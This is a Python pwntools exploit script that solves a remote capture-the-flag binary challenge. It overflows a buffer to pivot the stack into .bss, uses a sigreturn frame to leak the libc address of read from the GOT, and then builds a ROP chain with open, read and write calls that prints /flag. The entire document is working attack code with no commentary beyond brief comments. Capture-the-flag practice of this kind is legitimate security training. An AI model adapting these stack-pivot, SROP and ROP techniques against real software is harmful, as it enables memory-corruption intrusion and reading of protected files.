#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

# p = process('./pwn')
# p = gdb.debug('./pwn')
p = remote("pwn-17073eccfa.challenge.xctf.org.cn", 9999, ssl=True)

elf = ELF('./pwn')

p.sendafter(b'hey hey what are you doing here?\n', b"AAA".ljust(0x50, b'\x00'))

main_puts = 0x4012B3
main_read = 0x4012B8
syscall = 0x4012FA
new_stack1 = elf.bss() + 0x400

# the first stack pivot to new_stack1
payload = b'A' * 0x70 + p64(new_stack1) + p64(main_read)
p.sendafter(b'I say STOP doing this!\n', payload.ljust(0x200, b'\x00'))

# srop
sigframe = SigreturnFrame()
sigframe.rdi = elf.got['read']
sigframe.rsp = new_stack1
sigframe.rbp = new_stack1
sigframe.rip = main_puts
payload = b'A' * 0x70 + p64(new_stack1+0x8) + p64(main_read) + p64(syscall) + bytes(sigframe)
p.send(payload.ljust(0x200, b'\x00'))

# control the return value to 15 and leak libc base address
p.send(b'A'*15)
libc_read = u64(p.recv(6).ljust(8, b'\x00'))
print(f"libc_read: {hex(libc_read)}")
libc_elf = ELF('./libc.so.6')
libc_base = libc_read - libc_elf.symbols['read']
print(f"libc_base: {hex(libc_base)}")
libc_rop = ROP(libc_elf)
pop_rdx_rbp = 0x4012FC
pop_rdi = libc_base + libc_rop.find_gadget(['pop rdi', 'ret']).address
pop_rsi = libc_base + libc_rop.find_gadget(['pop rsi', 'ret']).address
libc_open = libc_base + libc_elf.symbols['open']
libc_read = libc_base + libc_elf.symbols['read']
libc_write = libc_base + libc_elf.symbols['write']

# overwrite the return address of read directly
payload = b"A" * 0x68 
flag = new_stack1 + 0xb8
payload += p64(pop_rdi) + p64(flag) + p64(pop_rsi) + p64(0) + p64(pop_rdx_rbp) + p64(0) + p64(0) + p64(libc_open)
payload += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_read)
payload += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(flag) + p64(pop_rdx_rbp) + p64(0x100) + p64(0) + p64(libc_write)
payload += b"/flag\x00"
p.send(payload)

p.interactive()